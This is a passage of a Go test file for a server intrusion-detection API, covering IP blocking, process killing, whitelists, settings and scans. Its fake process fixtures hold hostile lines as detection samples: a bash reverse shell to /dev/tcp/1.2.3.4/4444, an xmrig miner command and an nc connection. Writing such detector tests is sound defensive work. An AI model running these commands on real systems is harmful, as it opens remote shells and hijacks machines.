	// a.firewallBlockIP (200 when the firewall is writable, 500 with a Chinese
	// error when no writable firewall backend is available).
	if rec := s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "block_ip", "ip": "not-ip"}); rec.Code != 400 {
		t.Errorf("block bad ip = %d", rec.Code)
	}
	if rec := s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "block_ip", "ip": "127.0.0.1"}); rec.Code != 400 {
		t.Errorf("block loopback = %d", rec.Code)
	}
	rec = s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "block_ip", "ip": "203.0.113.88"})
	switch rec.Code {
	case 200:
		if s05Decode(t, rec)["ok"] != true {
			t.Errorf("block ip resp = %v", s05Decode(t, rec))
		}
	case 500:
		if !strings.Contains(rec.Body.String(), "封禁 IP 失败") {
			t.Errorf("block ip error = %s", rec.Body.String())
		}
	default:
		t.Errorf("block ip unexpected status = %d %s", rec.Code, rec.Body.String())
	}
	// dryRun previews without touching the firewall.
	rec = s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "block_ip", "ip": "203.0.113.88", "dryRun": true})
	if rec.Code != 200 || s05Decode(t, rec)["dryRun"] != true {
		t.Errorf("block ip dryRun = %d %s", rec.Code, rec.Body.String())
	}
	rec = s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "block_ip", "ip": "203.0.113.88", "dryRun": true})
	if rec.Code != 200 {
		t.Errorf("block ip dryRun second = %d %s", rec.Code, rec.Body.String())
	}
	// kill_process: needs confirm, pid > 1, process lookup via fake runner (empty -> 404).
	if rec := s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "kill_process", "pid": 100}); rec.Code != 400 {
		t.Errorf("kill no confirm = %d", rec.Code)
	}
	if rec := s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "kill_process", "pid": 1, "confirm": true}); rec.Code != 400 {
		t.Errorf("kill pid 1 = %d", rec.Code)
	}
	if rec := s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "kill_process", "pid": 4242, "confirm": true}); rec.Code != 404 {
		t.Errorf("kill missing process = %d %s", rec.Code, rec.Body.String())
	}
	if rec := s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "unknown"}); rec.Code != 400 {
		t.Errorf("unknown respond = %d", rec.Code)
	}

	// Whitelist add/get/delete.
	rec = s05Do(t, a, "POST", "/intrusion/whitelist", map[string]any{"path": "/etc/ld.so.preload/", "process": "xmrig", "ip": "10.0.0.0/8"})
	if rec.Code != 200 {
		t.Fatalf("whitelist add = %d %s", rec.Code, rec.Body.String())
	}
	wl := s05Decode(t, rec)
	if len(wl["paths"].([]any)) != 1 || wl["paths"].([]any)[0] != "/etc/ld.so.preload" || len(wl["ips"].([]any)) != 1 {
		t.Errorf("whitelist = %v", wl)
	}
	if rec := s05Do(t, a, "POST", "/intrusion/whitelist", map[string]any{"ip": "bad"}); rec.Code != 400 {
		t.Errorf("whitelist bad ip = %d", rec.Code)
	}
	if rec := s05Do(t, a, "POST", "/intrusion/whitelist", map[string]any{"path": "relative"}); rec.Code != 400 {
		t.Errorf("whitelist bad path = %d", rec.Code)
	}
	rec = s05Do(t, a, "DELETE", "/intrusion/whitelist", map[string]any{"ip": "10.0.0.0/8"})
	if rec.Code != 200 || len(s05Decode(t, rec)["ips"].([]any)) != 0 {
		t.Errorf("whitelist delete = %d %s", rec.Code, rec.Body.String())
	}
	rec = s05Do(t, a, "GET", "/intrusion/whitelist", nil)
	if len(s05Decode(t, rec)["processes"].([]any)) != 1 {
		t.Errorf("whitelist get = %s", rec.Body.String())
	}

	// Settings toggle.
	rec = s05Do(t, a, "POST", "/intrusion/settings", map[string]any{"enabled": false, "intervalSec": 300, "watchedPaths": []string{"/etc"}})
	if rec.Code != 200 {
		t.Fatalf("settings = %d %s", rec.Code, rec.Body.String())
	}
	rec = s05Do(t, a, "GET", "/intrusion/status", nil)
	st = s05Decode(t, rec)
	if st["enabled"] != false || st["intervalSec"].(float64) != 300 || len(st["watchedPaths"].([]any)) != 1 {
		t.Errorf("status after update = %v", st)
	}
	if rec := s05Do(t, a, "POST", "/intrusion/settings", map[string]any{"intervalSec": 5}); rec.Code != 400 {
		t.Errorf("bad interval = %d", rec.Code)
	}
}

func TestS05KillProcessAllowedAndRejected(t *testing.T) {
	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, "fake", "ps_-o.out"), "www-data bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n")
	a, _ := s05NewApp(t, root)
	rec := s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "kill_process", "pid": 4242, "confirm": true})
	if rec.Code != 200 {
		t.Fatalf("kill suspicious = %d %s", rec.Code, rec.Body.String())
	}
	kr := s05Decode(t, rec)
	if kr["ok"] != true || kr["type"] != "kill_process" || kr["user"] != "www-data" {
		t.Errorf("kill resp = %v", kr)
	}
	// Root-owned process is refused.
	writeTestFile(t, filepath.Join(root, "fake", "ps_-o.out"), "root bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n")
	rec = s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "kill_process", "pid": 4243, "confirm": true})
	if rec.Code != 403 {
		t.Errorf("kill root process = %d %s", rec.Code, rec.Body.String())
	}
	// Harmless www-data process is refused.
	writeTestFile(t, filepath.Join(root, "fake", "ps_-o.out"), "www-data nginx: worker process\n")
	rec = s05Do(t, a, "POST", "/intrusion/respond", map[string]any{"type": "kill_process", "pid": 4244, "confirm": true})
	if rec.Code != 400 {
		t.Errorf("kill benign process = %d %s", rec.Code, rec.Body.String())
	}
}

func TestS05IntrusionScanWithSuspiciousProcessAndConn(t *testing.T) {
	root := s05Fixture(t)
	writeTestFile(t, filepath.Join(root, "fake", "ps_-eo.out"), `    1     0 root     /sbin/init
 2000     1 root     /usr/sbin/nginx: master process
 2001  2000 www-data nginx: worker process
 2002  2001 www-data sh -c id
 2003     1 root     /usr/bin/xmrig --pool stratum+tcp://p:3333
 2004     1 root     bash -i >& /dev/tcp/1.2.3.4/4444 0>&1
`)
	writeTestFile(t, filepath.Join(root, "fake", "ss_-tnp.out"), `State Recv-Q Send-Q Local Address:Port Peer Address:Port Process
ESTAB 0 0 10.0.0.5:45122 1.2.3.4:4444 users:(("nc",pid=2002,fd=3))
ESTAB 0 0 10.0.0.5:45123 93.184.216.34:443 users:(("curl",pid=1,fd=4))
`)
	a, _ := s05NewApp(t, root)
	rec := s05Do(t, a, "POST", "/intrusion/scan", map[string]any{"dryRun": true})
	if rec.Code != 200 {
		t.Fatalf("scan = %d %s", rec.Code, rec.Body.String())
	}
	res := s05Decode(t, rec)
	stats := res["stats"].(map[string]any)
	if stats["processes"].(float64) < 3 || stats["network"].(float64) != 1 {
		t.Errorf("stats = %v", stats)
	}
	types := map[string]int{}
	for _, e := range res["events"].([]any) {
		em := e.(map[string]any)
		if em["type"] == "process" || em["type"] == "network" {
			types[em["type"].(string)]++
		}
	}
	if types["process"] != 3 || types["network"] != 1 {
		t.Errorf("events types = %v", types)
	}
	// dryRun persists nothing.
	rec = s05Do(t, a, "GET", "/intrusion/events", nil)
	if len(s05Decode(t, rec)["items"].([]any)) != 0 {
		t.Errorf("dryRun persisted events")
	}
	// Real scan persists and dedupes on repeat.
	s05Do(t, a, "POST", "/intrusion/scan", nil)
	s05Do(t, a, "POST", "/intrusion/scan", nil)
	rec = s05Do(t, a, "GET", "/intrusion/events?type=process", nil)
	items := s05Decode(t, rec)["items"].([]any)
	if len(items) != 3 {
		t.Errorf("expected 3 deduped process events, got %d", len(items))
	}
}
